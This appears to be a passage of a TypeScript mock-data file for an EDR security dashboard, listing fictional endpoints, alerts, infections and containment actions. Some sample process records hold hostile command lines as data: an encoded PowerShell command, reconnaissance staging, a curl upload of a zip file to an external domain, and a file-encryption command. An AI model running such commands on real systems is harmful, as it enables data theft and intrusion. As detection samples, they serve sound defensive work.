import type { EDREndpoint, EDRProcess, EDRAlert } from '../types';

// --- Historical infection & containment types ---
export interface HistoricalInfection {
  id: string;
  endpointId: string;
  detectedAt: string;
  resolvedAt: string | null;
  malwareFamily: string;
  vector: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  status: 'contained' | 'eradicated' | 'active' | 'reinfection';
  mitreTechnique: string;
  lateralMovement: boolean;
  affectedFiles: number;
}

export interface ContainmentAction {
  id: string;
  endpointId: string;
  action: 'isolate' | 'release' | 'kill_process' | 'quarantine_file' | 'block_hash' | 'disable_account';
  performedBy: string;
  performedAt: string;
  reason: string;
  result: 'success' | 'failed' | 'partial';
  rollbackAvailable: boolean;
}

export interface SuspiciousGeoLogin {
  endpointId: string;
  user: string;
  sourceIP: string;
  country: string;
  city: string;
  timestamp: string;
  riskLevel: 'low' | 'medium' | 'high' | 'impossible_travel';
  normalLocation: string;
}

// --- Process tree builder ---
const makeProcessTree = (suspicious: boolean): EDRProcess[] => [
  { pid: 1, name: 'System', path: 'NT Kernel', user: 'SYSTEM', cpu: 0.1, memory: 4, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:00Z' },
  { pid: 4, name: 'smss.exe', path: 'C:\\Windows\\System32\\smss.exe', user: 'SYSTEM', cpu: 0, memory: 1, parentPid: 1, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:01Z' },
  { pid: 456, name: 'explorer.exe', path: 'C:\\Windows\\explorer.exe', user: 'john.doe', cpu: 2.1, memory: 85, parentPid: 4, status: 'running', isSuspicious: false, startTime: '2026-02-16T07:45:00Z' },
  ...(suspicious ? [
    { pid: 4892, name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', user: 'john.doe', cpu: 45.2, memory: 312, parentPid: 456, status: 'running' as const, isSuspicious: true, threatIndicators: ['Encoded command', 'Network callback', 'Memory injection'], commandLine: 'powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...', hash: 'a1b2c3d4e5f6...', startTime: '2026-02-16T08:13:10Z',
      children: [
        { pid: 5120, name: 'cmd.exe', path: 'C:\\Windows\\System32\\cmd.exe', user: 'john.doe', cpu: 1.5, memory: 12, parentPid: 4892, status: 'running' as const, isSuspicious: true, threatIndicators: ['Child of suspicious PowerShell'], commandLine: 'cmd.exe /c whoami /all > C:\\Users\\john.doe\\AppData\\Local\\Temp\\info.txt', startTime: '2026-02-16T08:13:15Z' },
        { pid: 5234, name: 'curl.exe', path: 'C:\\Windows\\System32\\curl.exe', user: 'john.doe', cpu: 8.3, memory: 45, parentPid: 4892, status: 'running' as const, isSuspicious: true, threatIndicators: ['Data exfiltration', 'C2 communication'], commandLine: 'curl.exe -X POST https://update-service-cdn.xyz/api/sync -d @C:\\Users\\john.doe\\collected_data.zip', startTime: '2026-02-16T08:14:00Z' },
      ]
    },
  ] : []),
];

const linuxProcessTree = (): EDRProcess[] => [
  { pid: 1, name: 'systemd', path: '/usr/lib/systemd/systemd', user: 'root', cpu: 0.1, memory: 12, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-10T00:00:00Z' },
  { pid: 1234, name: 'postgres', path: '/usr/bin/postgres', user: 'postgres', cpu: 15.2, memory: 512, parentPid: 1, status: 'running', isSuspicious: false, startTime: '2026-02-10T00:01:00Z' },
];

// --- 50+ Enterprise Endpoints ---
export const edrEndpoints: EDREndpoint[] = [
  // Finance
  { id: 'EP-001', hostname: 'FIN-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'compromised', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.2.100', user: 'john.doe', department: 'Finance', riskScore: 95, alertCount: 3, processes: makeProcessTree(true) },
  { id: 'EP-002', hostname: 'FIN-WS-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.1', ip: '10.0.2.101', user: 'a.chen', department: 'Finance', riskScore: 18, alertCount: 0, processes: makeProcessTree(false) },
  { id: 'EP-003', hostname: 'FIN-WS-03', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:18:30Z', agentVersion: '7.2.1', ip: '10.0.2.102', user: 'r.gupta', department: 'Finance', riskScore: 12, alertCount: 0, processes: [] },
  { id: 'EP-004', hostname: 'FIN-WS-04', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.2.103', user: 's.nakamura', department: 'Finance', riskScore: 22, alertCount: 1, processes: [] },
  { id: 'EP-005', hostname: 'FIN-WS-05', os: 'Windows 11', osVersion: '23H2', status: 'isolated', lastSeen: '2026-02-16T07:45:00Z', agentVersion: '7.2.0', ip: '10.0.2.104', user: 'l.martinez', department: 'Finance', riskScore: 78, alertCount: 2, processes: [] },
  { id: 'EP-006', hostname: 'FIN-WS-06', os: 'Windows 10', osVersion: '22H2', status: 'online', lastSeen: '2026-02-16T08:19:50Z', agentVersion: '7.1.9', ip: '10.0.2.105', user: 'k.osei', department: 'Finance', riskScore: 30, alertCount: 0, processes: [] },
  { id: 'EP-007', hostname: 'FIN-WS-07', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.2.106', user: 'd.kumar', department: 'Finance', riskScore: 8, alertCount: 0, processes: [] },
  // HR
  { id: 'EP-010', hostname: 'HR-LAP-01', os: 'Windows 11', osVersion: '23H2', status: 'compromised', lastSeen: '2026-02-16T08:19:30Z', agentVersion: '7.2.1', ip: '10.0.3.50', user: 'm.patel', department: 'HR', riskScore: 92, alertCount: 2, processes: [
    { pid: 1, name: 'System', path: 'NT Kernel', user: 'SYSTEM', cpu: 0.1, memory: 4, parentPid: 0, status: 'running', isSuspicious: false, startTime: '2026-02-15T06:00:00Z' },
    { pid: 7234, name: 'svchost_update.exe', path: 'C:\\Users\\m.patel\\AppData\\Local\\Temp\\svchost_update.exe', user: 'm.patel', cpu: 78.5, memory: 450, parentPid: 456, status: 'running', isSuspicious: true, threatIndicators: ['Masquerading as svchost', 'File encryption activity', 'Persistence mechanism'], commandLine: 'svchost_update.exe --encrypt-all --ext=.encrypted', hash: 'f7a8b9c0d1e2...', startTime: '2026-02-16T08:18:00Z' },
  ]},
  { id: 'EP-011', hostname: 'HR-LAP-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.3.51', user: 'j.williams', department: 'HR', riskScore: 14, alertCount: 0, processes: [] },
  { id: 'EP-012', hostname: 'HR-LAP-03', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:17:00Z', agentVersion: '7.2.1', ip: '10.0.3.52', user: 'p.singh', department: 'HR', riskScore: 10, alertCount: 0, processes: [] },
  { id: 'EP-013', hostname: 'HR-LAP-04', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.0', ip: '10.0.3.53', user: 'c.johnson', department: 'HR', riskScore: 6, alertCount: 0, processes: [] },
  { id: 'EP-014', hostname: 'HR-LAP-12', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.3.62', user: 'n.agarwal', department: 'HR', riskScore: 15, alertCount: 0, processes: [] },
  // IT / Infrastructure
  { id: 'EP-020', hostname: 'IT-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.22', user: 'admin.jones', department: 'IT', riskScore: 15, alertCount: 0, processes: makeProcessTree(false) },
  { id: 'EP-021', hostname: 'IT-WS-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:19:45Z', agentVersion: '7.2.1', ip: '10.0.1.23', user: 'b.thompson', department: 'IT', riskScore: 20, alertCount: 0, processes: [] },
  { id: 'EP-022', hostname: 'IT-WS-03', os: 'Ubuntu Desktop', osVersion: '22.04', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.1', ip: '10.0.1.24', user: 'r.kim', department: 'IT', riskScore: 10, alertCount: 0, processes: [] },
  { id: 'EP-023', hostname: 'IT-LAP-05', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'offline', lastSeen: '2026-02-16T02:30:00Z', agentVersion: '7.1.8', ip: '10.0.1.25', user: 'v.popov', department: 'IT', riskScore: 35, alertCount: 1, processes: [] },
  // Servers / Data Center
  { id: 'EP-030', hostname: 'DC-PRIMARY', os: 'Windows Server', osVersion: '2022', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.0.10', user: 'SYSTEM', department: 'Infrastructure', riskScore: 42, alertCount: 1, processes: makeProcessTree(false) },
  { id: 'EP-031', hostname: 'DC-SECONDARY', os: 'Windows Server', osVersion: '2022', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.0.11', user: 'SYSTEM', department: 'Infrastructure', riskScore: 28, alertCount: 0, processes: [] },
  { id: 'EP-032', hostname: 'SRV-DB-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.50', user: 'root', department: 'Infrastructure', riskScore: 35, alertCount: 1, processes: linuxProcessTree() },
  { id: 'EP-033', hostname: 'SRV-DB-02', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:19:55Z', agentVersion: '7.2.1', ip: '10.0.1.51', user: 'root', department: 'Infrastructure', riskScore: 25, alertCount: 0, processes: [] },
  { id: 'EP-034', hostname: 'SRV-APP-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.60', user: 'appuser', department: 'Infrastructure', riskScore: 30, alertCount: 0, processes: [] },
  { id: 'EP-035', hostname: 'SRV-APP-02', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.61', user: 'appuser', department: 'Infrastructure', riskScore: 22, alertCount: 0, processes: [] },
  { id: 'EP-036', hostname: 'SRV-MAIL-01', os: 'Windows Server', osVersion: '2022', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.30', user: 'SYSTEM', department: 'Infrastructure', riskScore: 40, alertCount: 1, processes: [] },
  { id: 'EP-037', hostname: 'SRV-FILE-01', os: 'Windows Server', osVersion: '2022', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.35', user: 'SYSTEM', department: 'Infrastructure', riskScore: 18, alertCount: 0, processes: [] },
  { id: 'EP-038', hostname: 'SRV-PROXY-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.40', user: 'proxy', department: 'Infrastructure', riskScore: 33, alertCount: 0, processes: [] },
  // Web / DMZ
  { id: 'EP-040', hostname: 'WEB-PROD-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.80', user: 'www-data', department: 'DMZ', riskScore: 55, alertCount: 1, processes: [] },
  { id: 'EP-041', hostname: 'WEB-PROD-02', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:19:45Z', agentVersion: '7.2.1', ip: '10.0.1.81', user: 'www-data', department: 'DMZ', riskScore: 48, alertCount: 0, processes: [] },
  { id: 'EP-042', hostname: 'WEB-STAGE-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.0', ip: '10.0.1.82', user: 'www-data', department: 'DMZ', riskScore: 20, alertCount: 0, processes: [] },
  { id: 'EP-043', hostname: 'API-GW-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.1.90', user: 'gateway', department: 'DMZ', riskScore: 38, alertCount: 0, processes: [] },
  // Engineering
  { id: 'EP-050', hostname: 'DEV-WS-01', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.0', ip: '10.0.4.10', user: 's.singh', department: 'Engineering', riskScore: 22, alertCount: 0, processes: [] },
  { id: 'EP-051', hostname: 'DEV-WS-02', os: 'Ubuntu Desktop', osVersion: '22.04', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.1', ip: '10.0.4.11', user: 'h.zhang', department: 'Engineering', riskScore: 16, alertCount: 0, processes: [] },
  { id: 'EP-052', hostname: 'DEV-WS-03', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.4.12', user: 'j.park', department: 'Engineering', riskScore: 10, alertCount: 0, processes: [] },
  { id: 'EP-053', hostname: 'DEV-WS-04', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:17:30Z', agentVersion: '7.2.1', ip: '10.0.4.13', user: 'a.romano', department: 'Engineering', riskScore: 14, alertCount: 0, processes: [] },
  { id: 'EP-054', hostname: 'DEV-WS-05', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:19:20Z', agentVersion: '7.2.0', ip: '10.0.4.14', user: 'e.okafor', department: 'Engineering', riskScore: 8, alertCount: 0, processes: [] },
  { id: 'EP-055', hostname: 'DEV-WS-06', os: 'Ubuntu Desktop', osVersion: '22.04', status: 'online', lastSeen: '2026-02-16T08:19:50Z', agentVersion: '7.2.1', ip: '10.0.4.15', user: 'm.liu', department: 'Engineering', riskScore: 12, alertCount: 0, processes: [] },
  { id: 'EP-056', hostname: 'DEV-BUILD-01', os: 'Ubuntu Server', osVersion: '22.04 LTS', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.4.100', user: 'ci-agent', department: 'Engineering', riskScore: 28, alertCount: 0, processes: [] },
  // Executive
  { id: 'EP-060', hostname: 'EXEC-LAP-01', os: 'Windows 11', osVersion: '23H2', status: 'offline', lastSeen: '2026-02-16T06:30:00Z', agentVersion: '7.1.9', ip: '10.0.5.10', user: 'ceo.kumar', department: 'Executive', riskScore: 8, alertCount: 0, processes: [] },
  { id: 'EP-061', hostname: 'EXEC-LAP-02', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:15:00Z', agentVersion: '7.2.1', ip: '10.0.5.11', user: 'cfo.tanaka', department: 'Executive', riskScore: 12, alertCount: 0, processes: [] },
  { id: 'EP-062', hostname: 'EXEC-LAP-03', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.5.12', user: 'cto.weber', department: 'Executive', riskScore: 10, alertCount: 0, processes: [] },
  // Legal / Compliance
  { id: 'EP-070', hostname: 'LEGAL-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.1', ip: '10.0.6.10', user: 'e.hassan', department: 'Legal', riskScore: 16, alertCount: 0, processes: [] },
  { id: 'EP-071', hostname: 'LEGAL-WS-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:18:30Z', agentVersion: '7.2.1', ip: '10.0.6.11', user: 'f.dubois', department: 'Legal', riskScore: 10, alertCount: 0, processes: [] },
  { id: 'EP-072', hostname: 'COMPL-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.0.6.20', user: 'g.rao', department: 'Compliance', riskScore: 14, alertCount: 0, processes: [] },
  // Operations / Facilities
  { id: 'EP-080', hostname: 'OPS-WS-01', os: 'Windows 10', osVersion: '22H2', status: 'online', lastSeen: '2026-02-16T08:16:00Z', agentVersion: '7.1.9', ip: '10.0.7.10', user: 'r.brown', department: 'Operations', riskScore: 25, alertCount: 0, processes: [] },
  { id: 'EP-081', hostname: 'OPS-WS-02', os: 'Windows 10', osVersion: '22H2', status: 'online', lastSeen: '2026-02-16T08:17:00Z', agentVersion: '7.1.9', ip: '10.0.7.11', user: 't.silva', department: 'Operations', riskScore: 20, alertCount: 0, processes: [] },
  { id: 'EP-082', hostname: 'FAC-KIOSK-01', os: 'Windows 10 IoT', osVersion: 'LTSC', status: 'online', lastSeen: '2026-02-16T08:15:00Z', agentVersion: '7.1.5', ip: '10.0.7.50', user: 'kiosk', department: 'Facilities', riskScore: 45, alertCount: 1, processes: [] },
  { id: 'EP-083', hostname: 'FAC-KIOSK-02', os: 'Windows 10 IoT', osVersion: 'LTSC', status: 'offline', lastSeen: '2026-02-15T22:00:00Z', agentVersion: '7.1.5', ip: '10.0.7.51', user: 'kiosk', department: 'Facilities', riskScore: 50, alertCount: 0, processes: [] },
  // Sales / Marketing
  { id: 'EP-090', hostname: 'SALES-LAP-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.1', ip: '10.0.8.10', user: 'b.novak', department: 'Sales', riskScore: 18, alertCount: 0, processes: [] },
  { id: 'EP-091', hostname: 'SALES-LAP-02', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.0', ip: '10.0.8.11', user: 'l.chen', department: 'Sales', riskScore: 10, alertCount: 0, processes: [] },
  { id: 'EP-092', hostname: 'MKT-WS-01', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.1', ip: '10.0.8.20', user: 'k.reed', department: 'Marketing', riskScore: 8, alertCount: 0, processes: [] },
  // APAC / EMEA Remote
  { id: 'EP-100', hostname: 'APAC-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:20:00Z', agentVersion: '7.2.1', ip: '10.10.1.10', user: 'y.tanaka', department: 'APAC-Finance', riskScore: 20, alertCount: 0, processes: [] },
  { id: 'EP-101', hostname: 'APAC-WS-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:19:00Z', agentVersion: '7.2.1', ip: '10.10.1.11', user: 'w.lee', department: 'APAC-Operations', riskScore: 15, alertCount: 0, processes: [] },
  { id: 'EP-102', hostname: 'EMEA-WS-01', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:18:00Z', agentVersion: '7.2.1', ip: '10.20.1.10', user: 'a.muller', department: 'EMEA-Finance', riskScore: 12, alertCount: 0, processes: [] },
  { id: 'EP-103', hostname: 'EMEA-WS-02', os: 'Windows 11', osVersion: '23H2', status: 'online', lastSeen: '2026-02-16T08:17:30Z', agentVersion: '7.2.1', ip: '10.20.1.11', user: 'p.moreau', department: 'EMEA-Operations', riskScore: 18, alertCount: 0, processes: [] },
  { id: 'EP-104', hostname: 'EMEA-LAP-03', os: 'macOS', osVersion: 'Sonoma 14.3', status: 'offline', lastSeen: '2026-02-15T18:00:00Z', agentVersion: '7.2.0', ip: '10.20.1.12', user: 'c.rossi', department: 'EMEA-Sales', riskScore: 30, alertCount: 0, processes: [] },
];

// --- Threat Alerts ---
export const edrAlerts: EDRAlert[] = [
  { id: 'EDR-001', timestamp: '2026-02-16T08:13:12Z', endpointId: 'EP-001', hostname: 'FIN-WS-01', severity: 'critical', threatType: 'Living off the Land (LOLBin)', description: 'Encoded PowerShell execution spawning reconnaissance commands and data staging', status: 'new', mitreTechnique: 'T1059.001', filePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', recommendation: 'Isolate endpoint immediately. Collect memory dump. Check for lateral movement.' },
  { id: 'EDR-002', timestamp: '2026-02-16T08:14:02Z', endpointId: 'EP-001', hostname: 'FIN-WS-01', severity: 'high', threatType: 'Data Exfiltration', description: 'Large data upload to uncategorized external domain via curl.exe', status: 'new', mitreTechnique: 'T1041', filePath: 'C:\\Windows\\System32\\curl.exe', processName: 'curl.exe', recommendation: 'Block destination IP/domain at firewall. Preserve network captures.' },
  { id: 'EDR-003', timestamp: '2026-02-16T08:18:02Z', endpointId: 'EP-010', hostname: 'HR-LAP-01', severity: 'critical', threatType: 'Ransomware', description: 'Mass file encryption detected - svchost_update.exe masquerading as system process', status: 'new', mitreTechnique: 'T1486', filePath: 'C:\\Users\\m.patel\\AppData\\Local\\Temp\\svchost_update.exe', fileHash: 'f7a8b9c0d1e2...', processName: 'svchost_update.exe', recommendation: 'Isolate endpoint. Do NOT restart. Preserve encryption artifacts for decryption analysis.' },
  { id: 'EDR-004', timestamp: '2026-02-16T08:16:48Z', endpointId: 'EP-040', hostname: 'WEB-PROD-01', severity: 'high', threatType: 'Web Shell', description: 'Suspicious PHP file created in web root after SQL injection attempts', status: 'new', mitreTechnique: 'T1505.003', filePath: '/var/www/html/.system_health.php', processName: 'apache2', recommendation: 'Remove web shell. Audit web application for vulnerabilities. Review access logs.' },
  { id: 'EDR-005', timestamp: '2026-02-16T08:17:18Z', endpointId: 'EP-036', hostname: 'SRV-MAIL-01', severity: 'medium', threatType: 'Suspicious Email Attachment', description: 'Malicious macro-enabled document detected and quarantined', status: 'investigating', mitreTechnique: 'T1566.001', filePath: 'C:\\Quarantine\\salary_update.xlsm', processName: 'msexchange.exe', recommendation: 'Confirm quarantine. Check if any user opened the attachment. Review email gateway rules.' },
  { id: 'EDR-006', timestamp: '2026-02-16T07:45:00Z', endpointId: 'EP-005', hostname: 'FIN-WS-05', severity: 'high', threatType: 'Credential Dumping', description: 'Mimikatz-like behavior detected accessing LSASS memory', status: 'investigating', mitreTechnique: 'T1003.001', filePath: 'C:\\Users\\l.martinez\\Downloads\\diagnostics.exe', processName: 'diagnostics.exe', recommendation: 'Force password reset for all accounts accessed from this endpoint. Review Kerberos ticket activity.' },
  { id: 'EDR-007', timestamp: '2026-02-16T06:30:00Z', endpointId: 'EP-030', hostname: 'DC-PRIMARY', severity: 'medium', threatType: 'Kerberoasting', description: 'Abnormal volume of TGS requests for service accounts detected', status: 'new', mitreTechnique: 'T1558.003', processName: 'lsass.exe', recommendation: 'Audit service account passwords. Check for recently created SPNs. Review DC logs for anomalous logins.' },
  { id: 'EDR-008', timestamp: '2026-02-16T05:12:00Z', endpointId: 'EP-082', hostname: 'FAC-KIOSK-01', severity: 'medium', threatType: 'Unauthorized Software', description: 'Remote access tool (AnyDesk) installed without IT approval on kiosk device', status: 'new', mitreTechnique: 'T1219', filePath: 'C:\\Users\\kiosk\\AppData\\Roaming\\AnyDesk\\AnyDesk.exe', processName: 'AnyDesk.exe', recommendation: 'Remove unauthorized software. Review kiosk lockdown policy. Check for data access during session.' },
  { id: 'EDR-009', timestamp: '2026-02-16T04:00:00Z', endpointId: 'EP-023', hostname: 'IT-LAP-05', severity: 'low', threatType: 'Outdated Agent', description: 'EDR agent version 7.1.8 is 2 major versions behind — reduced detection coverage', status: 'new', mitreTechnique: '', processName: 'edr-agent.exe', recommendation: 'Schedule agent update. Verify device is reachable for remote push.' },
  { id: 'EDR-010', timestamp: '2026-02-16T03:22:00Z', endpointId: 'EP-004', hostname: 'FIN-WS-04', severity: 'low', threatType: 'Policy Violation', description: 'USB mass storage device connected — violates endpoint DLP policy', status: 'investigating', mitreTechnique: 'T1052.001', processName: 'explorer.exe', recommendation: 'Review DLP logs. Confirm if data was copied. Remind user of acceptable use policy.' },
];

// --- Historical Infection Events ---
export const historicalInfections: HistoricalInfection[] = [
  { id: 'INF-001', endpointId: 'EP-001', detectedAt: '2026-01-28T14:22:00Z', resolvedAt: '2026-01-28T16:45:00Z', malwareFamily: 'Emotet', vector: 'Phishing email attachment', severity: 'critical', status: 'eradicated', mitreTechnique: 'T1566.001', lateralMovement: true, affectedFiles: 342 },
  { id: 'INF-002', endpointId: 'EP-010', detectedAt: '2026-02-02T09:15:00Z', resolvedAt: '2026-02-02T11:30:00Z', malwareFamily: 'TrickBot', vector: 'Drive-by download', severity: 'high', status: 'eradicated', mitreTechnique: 'T1189', lateralMovement: false, affectedFiles: 18 },
  { id: 'INF-003', endpointId: 'EP-040', detectedAt: '2026-02-05T22:10:00Z', resolvedAt: '2026-02-06T03:00:00Z', malwareFamily: 'WebShell (China Chopper)', vector: 'SQL Injection → RCE', severity: 'critical', status: 'eradicated', mitreTechnique: 'T1505.003', lateralMovement: false, affectedFiles: 3 },
  { id: 'INF-004', endpointId: 'EP-030', detectedAt: '2026-01-15T03:00:00Z', resolvedAt: '2026-01-15T08:00:00Z', malwareFamily: 'Cobalt Strike Beacon', vector: 'Lateral movement from EP-001', severity: 'critical', status: 'eradicated', mitreTechnique: 'T1071.001', lateralMovement: true, affectedFiles: 0 },
  { id: 'INF-005', endpointId: 'EP-082', detectedAt: '2026-02-10T16:30:00Z', resolvedAt: null, malwareFamily: 'CryptoMiner', vector: 'Unauthorized software install', severity: 'medium', status: 'contained', mitreTechnique: 'T1496', lateralMovement: false, affectedFiles: 1 },
  { id: 'INF-006', endpointId: 'EP-050', detectedAt: '2026-01-20T11:00:00Z', resolvedAt: '2026-01-20T12:00:00Z', malwareFamily: 'Adware (BrowserAssistant)', vector: 'Software bundle', severity: 'low', status: 'eradicated', mitreTechnique: 'T1176', lateralMovement: false, affectedFiles: 5 },
  { id: 'INF-007', endpointId: 'EP-005', detectedAt: '2026-02-14T10:00:00Z', resolvedAt: '2026-02-14T14:00:00Z', malwareFamily: 'Mimikatz', vector: 'Manual execution (insider)', severity: 'critical', status: 'eradicated', mitreTechnique: 'T1003.001', lateralMovement: true, affectedFiles: 0 },
  { id: 'INF-008', endpointId: 'EP-010', detectedAt: '2026-02-16T08:18:00Z', resolvedAt: null, malwareFamily: 'Unknown Ransomware', vector: 'Phishing → payload drop', severity: 'critical', status: 'active', mitreTechnique: 'T1486', lateralMovement: false, affectedFiles: 1247 },
  { id: 'INF-009', endpointId: 'EP-036', detectedAt: '2026-02-08T07:00:00Z', resolvedAt: '2026-02-08T09:30:00Z', malwareFamily: 'Qakbot', vector: 'Malicious email link', severity: 'high', status: 'eradicated', mitreTechnique: 'T1566.002', lateralMovement: false, affectedFiles: 12 },
  { id: 'INF-010', endpointId: 'EP-001', detectedAt: '2026-02-16T08:13:10Z', resolvedAt: null, malwareFamily: 'LOLBin abuse (fileless)', vector: 'Encoded PowerShell', severity: 'critical', status: 'active', mitreTechnique: 'T1059.001', lateralMovement: true, affectedFiles: 0 },
];

// --- Containment History ---
export const containmentHistory: ContainmentAction[] = [
  { id: 'CA-001', endpointId: 'EP-005', action: 'isolate', performedBy: 'admin.jones', performedAt: '2026-02-14T10:15:00Z', reason: 'Mimikatz detected — credential harvesting in progress', result: 'success', rollbackAvailable: true },
  { id: 'CA-002', endpointId: 'EP-005', action: 'kill_process', performedBy: 'admin.jones', performedAt: '2026-02-14T10:18:00Z', reason: 'Terminate diagnostics.exe (PID 8823)', result: 'success', rollbackAvailable: false },
  { id: 'CA-003', endpointId: 'EP-005', action: 'block_hash', performedBy: 'admin.jones', performedAt: '2026-02-14T10:20:00Z', reason: 'Block hash a3f8...across all endpoints', result: 'success', rollbackAvailable: true },
  { id: 'CA-004', endpointId: 'EP-005', action: 'disable_account', performedBy: 'admin.jones', performedAt: '2026-02-14T10:25:00Z', reason: 'Disable l.martinez AD account pending investigation', result: 'success', rollbackAvailable: true },
  { id: 'CA-005', endpointId: 'EP-005', action: 'release', performedBy: 'b.thompson', performedAt: '2026-02-14T14:30:00Z', reason: 'Investigation complete — endpoint cleaned and re-imaged', result: 'success', rollbackAvailable: false },
  { id: 'CA-006', endpointId: 'EP-040', action: 'quarantine_file', performedBy: 'r.kim', performedAt: '2026-02-06T01:00:00Z', reason: 'Quarantine web shell .system_health.php', result: 'success', rollbackAvailable: true },
  { id: 'CA-007', endpointId: 'EP-001', action: 'isolate', performedBy: 'SOC-Auto', performedAt: '2026-01-28T14:25:00Z', reason: 'Auto-isolation triggered by Emotet detection', result: 'success', rollbackAvailable: true },
  { id: 'CA-008', endpointId: 'EP-001', action: 'release', performedBy: 'admin.jones', performedAt: '2026-01-28T17:00:00Z', reason: 'Emotet fully eradicated — endpoint cleared', result: 'success', rollbackAvailable: false },
  { id: 'CA-009', endpointId: 'EP-082', action: 'kill_process', performedBy: 'b.thompson', performedAt: '2026-02-10T16:45:00Z', reason: 'Terminate cryptominer process', result: 'success', rollbackAvailable: false },
  { id: 'CA-010', endpointId: 'EP-030', action: 'block_hash', performedBy: 'SOC-Auto', performedAt: '2026-01-15T03:30:00Z', reason: 'Block Cobalt Strike beacon hash across fleet', result: 'success', rollbackAvailable: true },
];

// --- Suspicious Geo Logins ---
export const suspiciousGeoLogins: SuspiciousGeoLogin[] = [
  { endpointId: 'EP-001', user: 'john.doe', sourceIP: '185.220.101.45', country: 'Russia', city: 'Moscow', timestamp: '2026-02-16T07:58:00Z', riskLevel: 'impossible_travel', normalLocation: 'Mumbai, IN' },
